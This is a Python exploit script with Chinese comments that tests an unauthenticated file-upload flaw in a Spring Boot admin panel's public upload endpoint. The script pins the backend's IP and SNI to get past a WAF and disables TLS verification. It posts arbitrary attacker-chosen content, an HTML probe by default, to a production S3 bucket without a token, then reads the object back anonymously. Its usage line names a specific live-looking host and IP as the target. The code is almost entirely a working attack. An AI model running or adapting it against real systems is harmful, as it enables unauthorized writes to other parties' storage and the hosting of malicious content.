#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Spring Boot 后台 /api/core/v1/file/public/upload 未授权文件上传验证脚本
（public 匿名命名空间 → 生产 S3 桶任意内容写入 + 匿名回读）

适用：接口前缀 /api/core/v1、响应体 {code,errorMsg,data}、错误码 300xxx=token错误 的
      Spring Boot + umi/antd-admin 后台；存储后端为 AWS S3（对象 URL 形如
      https://<bucket>.s3.<region>.amazonaws.com/uploads/<19位雪花ID>）。

注意：
 - Host 与 SNI 必须都钉真实后台 vhost，否则只会拿到 WAF 默认 404。
 - 系统代理/TUN 会污染结果，本脚本强制 trust_env=False；用 --ip 直连源站。
 - 建议请求间隔 >= 3s。

用法：
  python springboot_public_upload_s3_unauth.py --host sys.aurenix-admin.com --ip 18.163.130.179
  python springboot_public_upload_s3_unauth.py --host <vhost> --ip <ip> --file poc.html --ctype text/html
  python springboot_public_upload_s3_unauth.py --host <vhost> --ip <ip> --path /api/core/v1/file/public/upload
"""
import argparse
import hashlib
import os
import socket
import ssl
import sys
import time
import uuid

# ---- 极简 HTTPS 客户端：显式指定 SNI + 目标 IP，避免代理/DNS 干扰 ----
class RawHTTPS:
    def __init__(self, ip, port, sni, timeout=15):
        self.ip, self.port, self.sni, self.timeout = ip, port, sni, timeout

    def request(self, raw_bytes):
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        with socket.create_connection((self.ip, self.port), self.timeout) as sock:
            with ctx.wrap_socket(sock, server_hostname=self.sni) as tls:
                tls.sendall(raw_bytes)
                chunks = []
                while True:
                    try:
                        b = tls.recv(65536)
                    except socket.timeout:
                        break
                    if not b:
                        break
                    chunks.append(b)
                return b"".join(chunks)


def build_multipart(field, filename, ctype, body):
    b = "----ARTX" + uuid.uuid4().hex[:12].upper() + "BOUNDARY"
    head = (
        f"--{b}\r\n"
        f'Content-Disposition: form-data; name="{field}"; filename="{filename}"\r\n'
        f"Content-Type: {ctype}\r\n\r\n"
    ).encode()
    tail = f"\r\n--{b}--\r\n".encode()
    return head + body + tail, b


def parse(resp_raw):
    """粗略切分状态行/头/体"""
    sep = resp_raw.find(b"\r\n\r\n")
    head, body = resp_raw[:sep], resp_raw[sep + 4:]
    lines = head.split(b"\r\n")
    status = lines[0].decode("latin1", "replace")
    headers = {}
    for ln in lines[1:]:
        if b":" in ln:
            k, v = ln.split(b":", 1)
            headers[k.decode().strip().lower()] = v.decode("latin1").strip()
    return status, headers, body


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True, help="真实后台 vhost，如 sys.example-admin.com")
    ap.add_argument("--ip", required=True, help="该 vhost 的 A 记录 IP")
    ap.add_argument("--port", type=int, default=443)
    ap.add_argument("--path", default="/api/core/v1/file/public/upload")
    ap.add_argument("--field", default="file", help="multipart part 名，默认 file")
    ap.add_argument("--file", default=None, help="待上传本地文件（默认内置 html 探针）")
    ap.add_argument("--ctype", default="text/html", help="part 的 Content-Type，默认 text/html")
    ap.add_argument("--control", default="/api/core/v1/area/list", help="同主机对照接口（应回 token错误）")
    args = ap.parse_args()

    tag = "ARTX" + uuid.uuid4().hex[:8].upper()

    # 0) 正控：GET / 证明通道可达
    cli = RawHTTPS(args.ip, args.port, args.host)
    req = (f"GET / HTTP/1.1\r\nHost: {args.host}\r\nConnection: close\r\n\r\n").encode()
    try:
        r = cli.request(req)
        st, hd, bd = parse(r)
        print(f"[*] 正控 GET / -> {st} / {len(bd)}B / md5 {hashlib.md5(bd).hexdigest()[:16]}")
    except Exception as e:
        print(f"[!] 通道不可达（先排查 IP/SNI/代理）: {e}")
        return 2

    # 1) 对照：同主机受保护接口应回 code300 token错误
    req = (f"GET {args.control} HTTP/1.1\r\nHost: {args.host}\r\nConnection: close\r\n\r\n").encode()
    st, hd, bd = parse(cli.request(req))
    print(f"[*] 对照 {args.control} -> {st} / {bd[:160]!r}")
    if b"token" in bd and (b"300" in bd):
        print("    ^ 证实拦截器在工作，upload 若放行即为白名单漏洞")

    time.sleep(3)

    # 2) 未授权上传
    if args.file:
        body = open(args.file, "rb").read()
        filename = os.path.basename(args.file)
    else:
        body = f"<html><body>{tag}UPLOAD</body></html>".encode()
        filename = f"{tag.lower()}.html"

    payload, boundary = build_multipart(args.field, filename, args.ctype, body)
    req = (
        f"POST {args.path} HTTP/1.1\r\n"
        f"Host: {args.host}\r\n"
        f"Content-Type: multipart/form-data; boundary={boundary}\r\n"
        f"Content-Length: {len(payload)}\r\n"
        f"Connection: close\r\n\r\n"
    ).encode() + payload

    st, hd, bd = parse(cli.request(req))
    print(f"[*] POST {args.path} (零 Cookie / 零 token, filename={filename}, ctype={args.ctype})")
    print(f"    -> {st}")
    print(f"    -> {bd[:400]!r}")

    if b'"code":"200"' not in bd and b'"code": "200"' not in bd:
        print("[!] 未放行：检查路径前缀 / part 名 / 是否落到 WAF 默认站点")
        return 1

    # 3) 解析 S3 URL 并匿名回读
    import json, re
    m = re.search(r'"imageUrl"\s*:\s*"([^"]+)"', bd.decode("utf-8", "replace"))
    if not m:
        print("[!] 200 但未解析到 imageUrl，手工查看上面 body")
        return 1
    url = m.group(1)
    print(f"[+] 落地对象: {url}")

    host_part = url.split("//", 1)[1].split("/", 1)[0]
    path_part = "/" + url.split("//", 1)[1].split("/", 1)[1]
    s3 = RawHTTPS(host_part, 443, host_part)  # S3 走正常 DNS 即可；如被代理干扰传 --s3ip
    r = s3.request(f"GET {path_part} HTTP/1.1\r\nHost: {host_part}\r\nConnection: close\r\n\r\n".encode())
    st2, hd2, bd2 = parse(r)
    print(f"[*] 匿名回读 -> {st2}")
    print(f"    Content-Type: {hd2.get('content-type')}  Length: {hd2.get('content-length')}  "
          f"md5 {hashlib.md5(bd2).hexdigest()[:16]}")
    print(f"    body[:200] = {bd2[:200]!r}")
    ok = st2.endswith("200") and hd2.get("content-type", "").startswith(args.ctype.split(";")[0])
    print("[+] 判定：未授权上传成立（匿名写 + 匿名读，Content-Type 原样保留）" if ok
          else "[?] 上传成立，但回读类型/状态与预期不同，见上")
    return 0


if __name__ == "__main__":
    sys.exit(main())